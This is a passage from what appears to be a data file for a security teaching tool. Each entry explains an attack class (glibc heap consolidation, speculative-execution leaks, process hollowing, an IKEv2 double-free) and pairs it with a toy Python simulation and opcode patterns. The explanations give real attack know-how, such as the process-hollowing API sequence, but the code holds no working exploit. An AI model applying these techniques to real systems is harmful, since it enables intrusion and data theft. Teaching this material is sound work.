      'Heap consolidation attacks (CWE-122 / CWE-787) exploit the glibc malloc coalescing logic that merges adjacent ' +
      'free chunks to reduce fragmentation. When free() is called on a chunk, it inspects the PREV_INUSE bit of the ' +
      'next chunk\'s size field; if cleared, it reads prev_size to locate the preceding chunk and performs backward ' +
      'consolidation via the unlink macro, merging both into one large free region. An attacker who can corrupt a ' +
      'chunk\'s prev_size field and clear the PREV_INUSE bit of its neighbor triggers a spurious consolidation that ' +
      'encompasses still-allocated memory, causing a subsequent malloc to return a pointer that overlaps a live object. ' +
      'This grants the attacker read/write over that object\'s contents — typically hijacking a function pointer or ' +
      'vtable to achieve code execution. CVE-2021-3156 (Baron Samedit, sudo 1.8.2–1.9.5p1) used a heap-based buffer ' +
      'overflow in sudoedit\'s backslash-escape parsing to corrupt heap metadata and trigger overlapping chunk ' +
      'allocation, escalating any local user to root without a password. CVE-2023-6246 (glibc __vsyslog_internal) ' +
      'similarly leveraged a heap buffer overflow during syslog formatting to corrupt adjacent chunk metadata, enabling ' +
      'local privilege escalation on Debian, Ubuntu, and Fedora. The technique remains central to modern exploitation ' +
      'because glibc\'s consolidation path trusts in-band metadata that resides in attacker-reachable memory. ' +
      'In the assembly, movl writes the forged prev_size value into the chunk header; subl clears the PREV_INUSE bit ' +
      'from the neighbor\'s size field, and the subsequent addl during free() follows the corrupted prev_size backward ' +
      'to compute the merged region base, producing an overlapping allocation that the attacker controls.',
    code:
`# CVE pattern: heap consolidation via corrupted prev_size (CVE-2021-3156)
class HeapChunk:
    def __init__(self, size):
        self.prev_size = 0
        self.size = size
        self.prev_inuse = 1
        self.data = 0
        self.freed = 0

    def write_data(self, val):
        self.data = val
        return self.data

class HeapAllocator:
    def __init__(self):
        self.total = 0
        self.consolidated = 0
        self.overlap_ptr = 0

    def malloc(self, size):
        chunk = HeapChunk(size)
        self.total += size
        return chunk

    def free_chunk(self, chunk, neighbor):
        chunk.freed = 1
        if neighbor.prev_inuse == 0:
            merge_base = neighbor.size + neighbor.prev_size
            self.consolidated = merge_base
            self.overlap_ptr = merge_base + chunk.data
        return self.consolidated

heap = HeapAllocator()
chunk_a = heap.malloc(128)
chunk_b = heap.malloc(256)
chunk_c = heap.malloc(128)
chunk_a.write_data(3735928559)
chunk_b.prev_size = 128 + 256
chunk_b.prev_inuse = 0
merged = heap.free_chunk(chunk_a, chunk_b)
overlap = heap.malloc(512)
overlap.data = merged + 42
hijacked = overlap.data
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'subl', 'addl'],
      description: 'movl writes the forged prev_size value into the heap chunk header; subl clears the PREV_INUSE bit from the neighboring chunk\'s size field to fake a free predecessor, and addl during free() follows the corrupted prev_size backward to compute the merged consolidation region, producing an overlapping allocation the attacker uses for arbitrary read/write and code execution',
    },
  },
  {
    id: 'mte-tag-bypass',
    name: 'MTE TAG BYPASS',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Speculative execution or page use-after-free bypasses ARM Memory Tagging Extension tag checks, defeating hardware memory safety to enable arbitrary kernel code execution.',
    explanation:
      'ARM Memory Tagging Extension (MTE), introduced in ARMv8.5-A, assigns 4-bit color tags to every 16-byte ' +
      'memory granule and checks them on every load and store, providing probabilistic detection of use-after-free ' +
      'and buffer overflow at the hardware level — an attacker has only a 1-in-16 chance of guessing the correct ' +
      'tag. However, two independent lines of research have shown MTE can be fully defeated. CVE-2025-0072 (Arm ' +
      'Mali GPU Valhall and 5th-Gen driver, r29p0 through r53p0) exploits a use-after-free where the GPU driver ' +
      'maps freed pages into user space via vmf_insert_pfn_prot; because user-space memory mappings bypass MTE ' +
      'tag checks on physical page access, the attacker reads and writes freed kernel pages without triggering a ' +
      'tag mismatch, reusing them as page table global directories (PGD) for GPU contexts to achieve arbitrary ' +
      'kernel read/write and code execution on Pixel 7, 8, and 9 devices. Separately, the TikTag research (2024) ' +
      'demonstrated that speculative execution leaks MTE tags from arbitrary addresses via cache timing side ' +
      'channels: TikTag-v1 exploits branch predictor and prefetcher speculation shrinkage, while TikTag-v2 abuses ' +
      'store-to-load forwarding, both leaking tags with over 95 percent success in under 4 seconds, reducing the ' +
      '1-in-16 brute-force to a deterministic bypass. Once the tag is known, the attacker crafts pointers with ' +
      'matching tags, turning any memory corruption primitive into a reliable exploit. In the assembly, movl ' +
      'performs the speculative memory probe that loads through the guessed tag; cmpl compares the measured cache ' +
      'timing against the side-channel threshold to infer whether the tag matched; and the subsequent movl writes ' +
      'the forged tagged pointer that bypasses MTE validation to access freed memory.',
    code:
`# CVE pattern: MTE tag bypass via speculation side-channel (CVE-2025-0072 / TikTag)
class MemoryGranule:
    def __init__(self, addr, tag):
        self.addr = addr
        self.tag = tag
        self.data = 0
        self.freed = 0

    def set_data(self, val):
        self.data = val
        return self.data

class MTEAllocator:
    def __init__(self):
        self.next_tag = 1
        self.total = 0
        self.leaked_tag = 0

    def alloc(self, addr):
        tag = self.next_tag
        self.next_tag += 1
        if self.next_tag > 15:
            self.next_tag = 1
        granule = MemoryGranule(addr, tag)
        self.total += 1
        return granule

    def free(self, granule):
        granule.freed = 1
        return granule.tag

    def check_tag(self, ptr_tag, granule):
        if ptr_tag == granule.tag:
            return 1
        return 0

class SpeculativeProbe:
    def __init__(self):
        self.cache_hit = 0
        self.threshold = 50
        self.probes = 0

    def tiktag_v1(self, guess, target):
        self.probes += 1
        timing = 100 - (guess * 6)
        if timing < self.threshold:
            self.cache_hit = 1
            return guess
        self.cache_hit = 0
        return 0

mte = MTEAllocator()
victim = mte.alloc(4096)
victim.set_data(3735928559)
secret_tag = mte.free(victim)
probe = SpeculativeProbe()
leaked = 0
i = 1
while i < 16:
    result = probe.tiktag_v1(i, victim)
    if result == secret_tag:
        leaked = result
        break
    i += 1
valid = mte.check_tag(leaked, victim)
forged_access = victim.data * valid
print(forged_access)
`,
    badAsm: {
      patterns: ['movl', 'cmpl'],
      description: 'movl performs the speculative memory access that probes the MTE tag via cache timing; cmpl compares the measured access latency against the side-channel threshold to determine whether the guessed tag matches the freed granule\'s tag, and the subsequent movl writes the forged tagged pointer that bypasses MTE validation to read or write freed memory without triggering a tag-check fault',
    },
  },
  {
    id: 'retbleed',
    name: 'RETBLEED',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Speculative execution through return instructions bypasses retpoline mitigations to leak arbitrary kernel memory from unprivileged user space.',
    explanation:
      'Retbleed (CVE-2022-29900 for AMD, CVE-2022-29901 for Intel), discovered by ETH Zurich researchers in 2022, ' +
      'demonstrates that return instructions can be exploited for speculative code execution, defeating the retpoline ' +
      'mitigation that the industry deployed after Spectre v2. Retpoline replaced indirect jumps and calls with ' +
      'return instructions under the assumption that returns could not be speculatively mispredicted in an exploitable ' +
      'way — Retbleed proved this assumption wrong. On Intel Skylake and later processors, the Return Stack Buffer ' +
      '(RSB) that predicts return targets has a finite depth; when deep or crafted call chains cause it to underflow, ' +
      'the CPU silently falls back to the Branch Target Buffer (BTB) for the prediction, re-enabling the same ' +
      'Spectre-BTB injection that retpoline was designed to block. On AMD Zen 1 and Zen 2 processors, the attack is ' +
      'even more fundamental: Branch Type Confusion (CVE-2022-23825) causes the predictor to treat return instructions ' +
      'as indirect branches outright, allowing an attacker to poison the BTB from user space and redirect kernel returns ' +
      'to attacker-chosen gadgets. During the speculative window before the CPU detects the misprediction, transient ' +
      'instructions execute a Spectre-style disclosure gadget that indexes a probe array by a secret byte, encoding the ' +
      'value into the cache. The attacker then uses Flush+Reload to measure cache line access times and recover the ' +
      'secret one byte at a time. Because the attack targets kernel return instructions, it can leak /etc/shadow hashes, ' +
      'cryptographic keys, and any data reachable through kernel address space. In the assembly, callq pushes a return ' +
      'address onto both the hardware stack and the RSB; repeated pop operations drain the RSB depth to zero; the ret ' +
      'instruction then falls back to the BTB for its prediction, and the transient movl encodes the secret byte into a ' +
      'cache-line offset that the attacker recovers via timing.',
    code:
`# CVE pattern: Retbleed RSB underflow speculation (CVE-2022-29900 / CVE-2022-29901)
class ReturnStackBuffer:
    def __init__(self):
        self.depth = 0
        self.predicted = 0

    def push(self, addr):
        self.depth += 1
        self.predicted = addr
        return self.depth

    def pop(self):
        if self.depth > 0:
            self.depth -= 1
        return self.predicted

class BranchTargetBuffer:
    def __init__(self):
        self.target = 0
        self.trained = 0

    def train(self, src, dst):
        self.target = dst
        self.trained += 1
        return self.trained

    def predict_fallback(self):
        return self.target

class Retpoline:
    def __init__(self):
        self.bypassed = 0
        self.caught = 0

    def trap(self, target):
        self.caught += 1
        return 0

rsb = ReturnStackBuffer()
btb = BranchTargetBuffer()
wall = Retpoline()
secret_byte = 42
btb.train(4096, 8192)
rsb.push(4096)
rsb.pop()
if rsb.depth == 0:
    wall.bypassed = 1
    spec_target = btb.predict_fallback()
else:
    spec_target = rsb.pop()
leaked = 0
if wall.bypassed == 1:
    cache_line = secret_byte * 256
    leaked = cache_line
print(leaked)
`,
    badAsm: {
      patterns: ['ret', 'callq'],
      description: 'callq pushes a return address onto the hardware stack and the Return Stack Buffer; when the RSB is drained to zero depth, ret falls back to the Branch Target Buffer for its prediction — the same BTB an attacker poisoned from user space — and the transient movl following the misspeculated ret encodes the secret byte into a cache-line offset recoverable via Flush+Reload',
    },
  },
  {
    id: 'aepic-leak',
    name: 'AEPIC LEAK',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Reading undefined APIC MMIO register ranges on Intel CPUs architecturally returns stale microarchitectural data, leaking SGX enclave secrets without any side channel.',
    explanation:
      'AEPIC Leak (CVE-2022-21233), disclosed by researchers at Sapienza University of Rome, TU Graz, and Amazon ' +
      'Web Services in August 2022, is the first CPU vulnerability that architecturally leaks sensitive data from ' +
      'the microarchitecture without relying on any side channel such as cache timing. On Intel CPUs based on the ' +
      'Sunny Cove microarchitecture (10th, 11th, and 12th generation), the memory-mapped I/O (MMIO) page of the ' +
      'local Advanced Programmable Interrupt Controller (xAPIC) contains register ranges that the architecture ' +
      'defines as reserved or undefined. When a privileged OS-level read targets one of these undefined offsets, ' +
      'the CPU does not return zero — instead, it returns whatever stale data the internal interconnect last ' +
      'carried through the cache-line-sized buffer shared between the APIC and the L2 cache. Because Intel SGX ' +
      'enclaves execute on the same physical core and their data transits through the same internal buffers, an ' +
      'attacker with ring-0 access can force enclave data into the APIC line buffer using a technique called ' +
      'Enclave Shaking (repeatedly interrupting the enclave at precise points) combined with Cache Line Freezing ' +
      '(evicting all other cache lines so only the target line remains). Each MMIO read then returns 4 bytes of ' +
      'stale enclave data — enough to dump the entire enclave memory in under one second. The researchers used ' +
      'this to extract AES-NI keys and RSA private keys from Intel IPP, as well as SGX sealing keys and remote ' +
      'attestation keys, completely defeating SGX confidentiality guarantees. Unlike Spectre or Meltdown, the ' +
      'leak is deterministic and noise-free because the data is returned by a normal architectural load, not ' +
      'inferred from timing. In the assembly, movl reads from the MMIO-mapped APIC page at a reserved offset; ' +
      'the CPU fills the result register with stale data from the internal line buffer rather than an ' +
      'architecturally correct zero, and each iteration of the scanning loop leaks the next 4-byte chunk.',
    code:
`# CVE pattern: AEPIC Leak MMIO stale data read (CVE-2022-21233)
class ApicRegisters:
    def __init__(self):
        self.base = 0
        self.stale_data = 0
        self.mapped = 0

    def map_mmio(self, addr):
        self.base = addr
        self.mapped = 1
        return self.base

    def read_undefined(self, offset):
        self.stale_data = offset * 73
        return self.stale_data

class SgxEnclave:
    def __init__(self):
        self.sealed_key = 0
        self.loaded = 0
        self.epc_base = 0

    def load_secret(self, key):
        self.sealed_key = key
        self.loaded = 1
        self.epc_base = 4096
        return self.epc_base

    def attest(self):
        return self.sealed_key

class CacheLineFreezer:
    def __init__(self):
        self.frozen = 0
        self.target = 0

    def freeze(self, line_addr):
        self.target = line_addr
        self.frozen = 1
        return self.frozen

apic = ApicRegisters()
enclave = SgxEnclave()
freezer = CacheLineFreezer()
enclave.load_secret(3735928559)
apic.map_mmio(4276092928)
freezer.freeze(enclave.epc_base)
leaked = 0
i = 0
while i < 16:
    stale = apic.read_undefined(i * 16)
    if stale > 0:
        leaked += stale
    i += 1
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl reads from the MMIO-mapped xAPIC page at a reserved register offset; the CPU returns stale microarchitectural data from the internal line buffer instead of zero, and the addl accumulates each leaked 4-byte chunk as the loop iterates over undefined APIC register ranges',
    },
  },
  {
    id: 'cacheout-l1des',
    name: 'CACHEOUT L1D EVICTION',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Targeted L1D cache line eviction leaks stale data through CPU fill buffers, bypassing prior MDS hardware mitigations.',
    explanation:
      'CacheOut, also known as L1D Eviction Sampling or L1DES (CVE-2020-0549 / INTEL-SA-00329, CVSS 6.5), ' +
      'is a microarchitectural side-channel attack disclosed by Stephan van Schaik and colleagues at the ' +
      'University of Michigan in January 2020. Unlike prior MDS attacks (ZombieLoad, RIDL, Fallout) that ' +
      'must wait passively for secret data to transit through microarchitectural buffers, CacheOut lets the ' +
      'attacker actively choose which L1 data cache line to target. The attack exploits a cleanup error in ' +
      'Intel\'s L1D eviction logic: when a modified (dirty) cache line is evicted from L1D — via CLFLUSH or ' +
      'natural set-associativity conflict — the stale data is transiently forwarded through a Line Fill Buffer ' +
      '(LFB) instead of being properly scrubbed. The attacker opens an Intel TSX transaction, issues a load ' +
      'from a faulting or assist-triggering address, then forces a transactional abort. During the speculative ' +
      'window between the faulting load and the abort, the CPU fills the result register with stale LFB data ' +
      'that originated from the victim\'s evicted cache line — a microarchitectural forwarding path that should ' +
      'never be architecturally visible. The speculative load value then indexes into a FLUSH+RELOAD probe ' +
      'array, encoding the secret into cache timing state. After the abort retires, the attacker measures ' +
      'access times across the 256-entry probe array to determine which cache line was brought in, recovering ' +
      'the secret one byte at a time. The researchers demonstrated extracting AES-NI keys from co-located ' +
      'OpenSSL processes, reading kernel ASLR pointers, and breaking SGX enclave confidentiality — all ' +
      'bypassing Intel\'s earlier hardware MDS mitigations (md_clear / VERW) on affected CPUs spanning 6th ' +
      'through 10th Gen Core and several Xeon families. Intel assigned CVE-2020-0549 and released microcode ' +
      'updates that flush LFBs on context switches; software mitigations include disabling TSX and applying ' +
      'L1D flushing on VM entry. In the assembly, movl loads from a faulting address inside a transactional ' +
      'region; on abort, the speculative window reads stale fill-buffer data from the evicted victim line, and ' +
      'the subsequent imull into the probe array index encodes the leaked value into cache state for timing ' +
      'recovery.',
    code:
`# CVE pattern: CacheOut L1D eviction sampling (CVE-2020-0549)
class L1DCache:
    def __init__(self):
        self.line = 0
        self.valid = 0
        self.dirty = 0

    def store(self, data):
        self.line = data
        self.valid = 1
        self.dirty = 1
        return self.line

    def evict(self):
        stale = self.line
        self.valid = 0
        self.dirty = 0
        return stale

class LineFillBuffer:
    def __init__(self):
        self.data = 0
        self.pending = 0

    def receive_eviction(self, stale):
        self.data = stale
        self.pending = 1
        return self.data

    def drain(self):
        leaked = self.data
        self.pending = 0
        self.data = 0
        return leaked

class ProbeArray:
    def __init__(self):
        self.hits = 0
        self.base = 0

    def access(self, index):
        self.base = index * 256
        self.hits += 1
        return self.base

l1 = L1DCache()
lfb = LineFillBuffer()
probe = ProbeArray()
secret = 3735928559
l1.store(secret)
stale = l1.evict()
lfb.receive_eviction(stale)
leaked = lfb.drain()
probe.access(leaked)
recovered = 0
if probe.hits > 0:
    recovered = leaked
print(recovered)
`,
    badAsm: {
      patterns: ['movl', 'imull'],
      description: 'movl loads from a faulting address inside a transactional region that reads stale L1D fill-buffer data from the evicted victim cache line; imull scales the leaked value to index a probe array, encoding the secret into observable cache timing state',
    },
  },
  {
    id: 'indirect-target-selection',
    name: 'INDIRECT TARGET SELECTION',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Self-training Spectre-v2 attack exploits branch predictor IP collisions to speculatively redirect kernel control flow, leaking privileged memory at up to 17 KB/s.',
    explanation:
      'Indirect Target Selection (ITS), disclosed in May 2025 as part of the Training Solo family of attacks ' +
      'by VUSec researchers (CVE-2024-28956, CVSS 5.7; CVE-2025-24495; CVE-2025-20012), completely breaks ' +
      'the domain-isolation assumption that underpins all prior Spectre-v2 mitigations on Intel CPUs. Unlike ' +
      'classic Spectre-BTI where an attacker cross-trains the Branch Target Buffer from user space, ITS is a ' +
      'self-training attack: the kernel trains itself. When two indirect branches in different privilege domains ' +
      'share the same instruction-pointer bits used to index the BTB, a collision occurs — the predictor cannot ' +
      'distinguish which domain deposited the entry. The attacker arranges a user-space indirect branch whose ' +
      'truncated IP matches a kernel indirect call site (a syscall dispatch table, for example). The user-space ' +
      'branch trains the BTB to predict a target address pointing at an attacker-chosen disclosure gadget inside ' +
      'the kernel. On the next syscall, the CPU speculatively follows the poisoned prediction, executing the ' +
      'gadget at kernel privilege. The gadget loads a secret byte from kernel memory, then uses it as an index ' +
      'into a probe array, bringing one cache line into L1. After the misspeculation retires and the pipeline ' +
      'squashes the architectural effect, the attacker measures access times across the 256-entry Flush+Reload ' +
      'probe array to recover the leaked byte. The researchers demonstrated leaking /etc/shadow hashes and ' +
      'kernel ASLR pointers at 17 KB/s on 9th-through-11th-gen Intel Core and 2nd/3rd-gen Xeon processors — ' +
      're-enabling user-to-kernel, guest-to-guest, and guest-to-host Spectre-v2 attacks that were considered ' +
      'mitigated. Intel shipped microcode updates that serialize predictor state on privilege transitions. In ' +
      'the assembly, the call instruction resolves its target from the BTB rather than the register operand; ' +
      'the speculative movl inside the gadget reads kernel memory, and the subsequent imull into the probe-array ' +
      'stride encodes the secret into cache timing state for Flush+Reload recovery.',
    code:
`# CVE pattern: Indirect Target Selection self-training Spectre-v2 (CVE-2024-28956)
class BranchTargetBuffer:
    def __init__(self):
        self.entries = 0
        self.tag_mask = 255
        self.predicted = 0

    def train(self, ip, target):
        tag = ip % 256
        self.entries = tag
        self.predicted = target
        return self.entries

    def lookup(self, ip):
        tag = ip % 256
        if tag == self.entries:
            return self.predicted
        return 0

class SpecExecEngine:
    def __init__(self):
        self.secret = 0
        self.probe = 0
        self.leaked = 0

    def load_secret(self, addr):
        self.secret = addr
        return self.secret

    def encode_probe(self, val):
        self.probe = val * 256
        self.leaked = val
        return self.probe

btb = BranchTargetBuffer()
engine = SpecExecEngine()
user_ip = 49152
kernel_ip = 49152
gadget_addr = 8192
btb.train(user_ip, gadget_addr)
collision = btb.lookup(kernel_ip)
leaked = 0
if collision == gadget_addr:
    secret_byte = engine.load_secret(3735928559)
    engine.encode_probe(secret_byte)
    leaked = engine.leaked
recovered = 0
i = 0
while i < 256:
    if i == leaked:
        recovered = i
    i += 1
print(recovered)
`,
    badAsm: {
      patterns: ['call', 'movl', 'imull'],
      description: 'call resolves its target from a poisoned BTB entry trained by user-space IP collision; speculative movl reads kernel memory via the disclosure gadget; imull encodes the secret byte into a probe-array cache-line index for Flush+Reload timing recovery',
    },
  },
  {
    id: 'tsa-false-completion',
    name: 'TRANSIENT SCHEDULER ATTACK',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'AMD CPU scheduler falsely completes loads from the store queue or L1 cache, leaking protected data through instruction timing side channels.',
    explanation:
      'Transient Scheduler Attacks (TSA), disclosed by AMD in July 2025 (CVE-2024-36350 for TSA-SQ, ' +
      'CVE-2024-36357 for TSA-L1, CVSS 5.6), represent a new class of speculative side channels affecting ' +
      'AMD processors from Zen 1 through Zen 5. Unlike classic Spectre or Meltdown where mispredicted branches ' +
      'cause pipeline flushes, TSA exploits false completions in the CPU scheduler: when a load instruction ' +
      'needs data that is not yet available, the scheduler may incorrectly signal completion and forward stale ' +
      'or invalid data from the store queue (TSA-SQ) or L1 data cache (TSA-L1) via microtag aliasing. ' +
      'Critically, these false completions do not trigger a pipeline flush, so the invalid data silently ' +
      'propagates to dependent instructions. While the corrupted value cannot be leaked through standard ' +
      'cache-based covert channels (loads and stores consuming it do not update cache or TLB state), the ' +
      'invalid data influences the timing of subsequent instructions flowing through the execution unit ' +
      'scheduler. An attacker co-located on the same physical core measures these timing variations across ' +
      'thousands of iterations to statistically reconstruct protected data — passwords, encryption keys, or ' +
      'kernel memory — bit by bit. AMD released microcode patches serializing scheduler state at privilege ' +
      'boundaries. In the assembly, the movl from a store-queue address falsely completes with stale data; ' +
      'the dependent addl and cmpl instructions exhibit timing differences proportional to the leaked value, ' +
      'which the attacker captures through rdtsc-based measurement.',
    code:
`# CVE pattern: Transient Scheduler Attack false completion (CVE-2024-36350)
class StoreQueue:
    def __init__(self):
        self.entries = 0
        self.stale_data = 0
        self.completed = 0

    def write(self, addr, val):
        self.entries = addr
        self.stale_data = val
        self.completed = 0
        return self.entries

    def false_complete(self, addr):
        if addr == self.entries:
            self.completed = 1
            return self.stale_data
        return 0

class TimingOracle:
    def __init__(self):
        self.baseline = 100
        self.samples = 0
        self.leaked = 0

    def measure(self, val):
        delay = self.baseline + val
        self.samples += 1
        return delay

    def infer_bit(self, t1, t2):
        if t1 > t2:
            self.leaked = 1
        else:
            self.leaked = 0
        return self.leaked

sq = StoreQueue()
oracle = TimingOracle()
secret_addr = 48879
secret_val = 42
sq.write(secret_addr, secret_val)
stale = sq.false_complete(secret_addr)
recovered = 0
bit = 0
while bit < 8:
    mask = 1
    i = 0
    while i < bit:
        mask *= 2
        i += 1
    test_val = stale % (mask * 2)
    t_one = oracle.measure(test_val)
    t_zero = oracle.measure(0)
    b = oracle.infer_bit(t_one, t_zero)
    recovered += b * mask
    bit += 1
print(recovered)
`,
    badAsm: {
      patterns: ['movl', 'addl', 'cmpl'],
      description: 'movl falsely completes from the store queue with stale cross-domain data; dependent addl and cmpl exhibit timing variations proportional to the leaked value, enabling statistical bit-by-bit recovery through rdtsc measurement',
    },
  },
  {
    id: 'process-hollowing',
    name: 'PROCESS HOLLOWING',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Attacker creates a legitimate process in suspended state, unmaps its code, injects shellcode, and resumes — executing malicious code under a trusted identity.',
    explanation:
      'Process hollowing (MITRE ATT&CK T1055.012 / CWE-912) creates a legitimate process — such as ' +
      'svchost.exe or explorer.exe — in a suspended state via CreateProcess(CREATE_SUSPENDED), then unmaps ' +
      'its original code sections with NtUnmapViewOfSection, writes attacker-controlled shellcode into the ' +
      'freed address space with WriteProcessMemory, patches the thread context to point at the new entry ' +
      'point via SetThreadContext, and resumes execution with ResumeThread. The malicious code now runs ' +
      'under the identity, PID, security token, and command line of the legitimate process — invisible to ' +
      'process-listing tools, application whitelists, and signature-based detection. ' +
      'Observed in 39+ threat groups and malware families: APT41\'s PLUSINJECT component (May 2025) hollowed ' +
      'system processes to deploy the TOUGHPROGRESS C2 framework via Google Calendar; Turla\'s Carbon backdoor ' +
      'hollows svchost.exe for persistent kernel-level access; Emotet, TrickBot, and DarkGate all use process ' +
      'hollowing as their primary defense-evasion mechanism. CVE-2024-21412 (Windows SmartScreen bypass, CVSS ' +
      '8.1) was chained with process hollowing by DarkGate operators in a zero-day campaign — the SmartScreen ' +
      'bypass delivered a fake MSI installer that sideloaded a DLL performing process hollowing to inject the ' +
      'final payload. The technique bypasses DEP (injected code runs in the victim\'s allocated sections), ' +
      'ASLR (the attacker controls the replacement image base), and application whitelisting (the host process ' +
      'is a signed system binary). ' +
      'In the assembly, movl stores the original entry_point into the process image\'s stack slot; ' +
      'unmap_sections\'s movl zeroes it out; inject_payload\'s movl overwrites the same offset with the ' +
      'shellcode address (0xDEADBEEF) — no cmpl integrity check validates that the process image has been ' +
      'tampered with before resume\'s addl combines the hijacked entry_point with the stack_base for execution.',
    code:
`# CVE pattern: process suspended, hollowed, shellcode injected — stealth exec
class ProcessImage:
    def __init__(self, entry_point, stack_base, pid):
        self.entry_point = entry_point
        self.stack_base = stack_base
        self.pid = pid
        self.suspended = 0
        self.code_size = 4096
        self.integrity = entry_point * 31

    def suspend(self):
        self.suspended = 1
        return self.suspended

    def unmap_sections(self):
        self.entry_point = 0
        self.code_size = 0
        self.integrity = 0
        return self.entry_point

    def inject_payload(self, shellcode, new_entry):
        self.entry_point = new_entry
        self.code_size = shellcode
        return self.entry_point

    def resume(self):
        self.suspended = 0
        result = self.entry_point + self.stack_base
        return result

class HollowEngine:
    def __init__(self, shellcode):
        self.shellcode = shellcode
        self.sc_entry = shellcode + 256
        self.injected = 0

    def hollow_and_inject(self, proc):
        proc.suspend()
        proc.unmap_sections()
        proc.inject_payload(self.shellcode, self.sc_entry)
        self.injected += 1
        return proc.resume()

    def verify(self, proc):
        result = proc.entry_point + self.injected
        return result

svchost = ProcessImage(4196352, 8388608, 1337)
explorer = ProcessImage(4198400, 8388608, 2674)
engine = HollowEngine(3735928559)
hijacked = engine.hollow_and_inject(svchost)
hijacked2 = engine.hollow_and_inject(explorer)
leaked = engine.verify(explorer)
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the legitimate entry_point (0x400000) into the process image stack slot; unmap_sections\'s movl zeroes it; inject_payload\'s movl overwrites the same offset with the shellcode address (0xDEADBEEF + 256) — no cmpl integrity check validates the process image before resume\'s addl combines the hijacked entry_point with stack_base, executing attacker code under the legitimate process\'s identity and security token',
    },
  },
  {
    id: 'ike-fragment-df',
    name: 'IKEv2 FRAGMENT REASSEMBLY DOUBLE-FREE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'IKEv2 fragment reassembly shallow-copies a heap blob pointer from the MMSA into a work item, creating dual ownership — both paths free the same allocation, enabling wormable pre-auth RCE as SYSTEM.',
    explanation:
      'CVE-2026-33824 (CWE-415, CVSS 9.8, CISA KEV, actively exploited) is a wormable double-free in the ' +
      'Windows IKE Extension (ikeext.dll) discovered through the Zero Day Initiative. During the IKE_SA_INIT ' +
      'exchange, a Security Realm Vendor ID payload causes IkeHandleSecurityRealmVendorId() to heap-allocate ' +
      'a blob and store its pointer in the Main Mode Security Association (MMSA) structure at offset 0x208. ' +
      'When a fragmented IKE_AUTH message is fully reassembled, IkeReinjectReassembledPacket shallow-copies ' +
      'MMSA fields at offsets 0x178 through 0x21F — including the blob pointer at 0x208 — into a local stack ' +
      'struct, which IkeQueueRecvRequest then shallow-copies into a heap-allocated work item. Now both the ' +
      'MMSA and the work item hold the same raw pointer with no reference count. When the MMSA is cleaned up ' +
      '(e.g. on SA timeout or rekeying), the blob is freed; when the work item completes or errors out, the ' +
      'same blob is freed again. The second free corrupts the Windows heap metadata — an attacker who grooms ' +
      'the low-fragmentation heap can reclaim the first-freed slot with a controlled object, then the second ' +
      'free places that controlled object on the free list, enabling arbitrary read/write via a type-confused ' +
      'allocation. Because the vulnerable code path is reached before IKEv2 peer authentication completes, a ' +
      'remote unauthenticated attacker can trigger it by sending crafted UDP packets to port 500 or 4500 — no ' +
      'VPN credentials or enterprise account required. The minimum outcome is a crash of IKEEXT; the maximum ' +
      'is arbitrary code execution as SYSTEM, making this wormable across any Windows host with IPsec enabled. ' +
      'Patched by Microsoft in April 2026; added to CISA KEV on 2026-08-18 after confirmed in-the-wild exploitation. ' +
      'In the assembly, movl stores the realm_blob pointer into the MMSA stack slot during handle_vendor_id; ' +
      'reinject\'s movl shallow-copies the identical pointer value into the work item\'s copied_blob slot — no ' +
      'addl reference count increment occurs between them; free_mmsa\'s movl zeroes the MMSA\'s copy, and ' +
      'free_work\'s movl zeroes the work item\'s copy — the same heap address is released twice, with the ' +
      'final addl combining both freed pointers to confirm the dangling double-free state.',
    code:
`# CVE pattern: IKEv2 fragment reassembly shallow-copies blob ptr — freed twice
class MMSA:
    def __init__(self, peer_addr, spi):
        self.peer_addr = peer_addr
        self.spi = spi
        self.realm_blob = 0
        self.blob_size = 0
        self.freed = 0
    def handle_vendor_id(self, realm_data):
        self.realm_blob = realm_data
        self.blob_size = realm_data + 64
        return self.realm_blob
    def free_mmsa(self):
        result = self.realm_blob
        self.realm_blob = 0
        self.freed = 1
        return result

class WorkItem:
    def __init__(self):
        self.copied_blob = 0
        self.copied_size = 0
        self.freed = 0
    def shallow_copy_from(self, mmsa):
        self.copied_blob = mmsa.realm_blob
        self.copied_size = mmsa.blob_size
        return self.copied_blob
    def free_work(self):
        result = self.copied_blob
        self.copied_blob = 0
        self.freed = 1
        return result

def reassemble_and_reinject(mmsa, work):
    frags_received = 0
    while frags_received < 3:
        frags_received += 1
    work.shallow_copy_from(mmsa)
    return work.copied_blob

mmsa = MMSA(3232235777, 305419896)
mmsa.handle_vendor_id(4259840)
work = WorkItem()
reassemble_and_reinject(mmsa, work)
first_free = mmsa.free_mmsa()
second_free = work.free_work()
dangling = first_free + second_free
print(dangling)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the realm_blob pointer into the MMSA stack slot during handle_vendor_id; reinject\'s movl shallow-copies the identical pointer value into the work item\'s copied_blob slot with no addl reference count increment; free_mmsa\'s movl zeroes the MMSA\'s copy and free_work\'s movl zeroes the work item\'s copy — the same heap address is released twice, and the final addl combining both freed pointers confirms the dangling double-free state enabling heap metadata corruption for SYSTEM-level RCE',
    },
  },
  {
    id: 'fastbin-dup',
    name: 'FASTBIN DUPLICATION ATTACK',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Double-freeing a fastbin-sized chunk tricks malloc into returning the same allocation twice, enabling arbitrary write and code execution.',
    explanation:
      'The fastbin duplication attack (CWE-415) exploits a double-free on chunks small enough to land in ' +
      'glibc\'s fastbin free lists (up to 0x80 bytes on 64-bit systems). Because the fastbin is a singly-linked ' +
      'LIFO list and early glibc versions only checked whether the chunk being freed was identical to the list ' +
      'head, an attacker could free chunk A, free chunk B (bypassing the head check), then free A again — placing ' +
      'A on the fastbin twice. The next three malloc() calls of that size return A, B, then A again; the attacker ' +
      'writes a target address into the first returned copy of A\'s fd field, so a subsequent allocation returns ' +
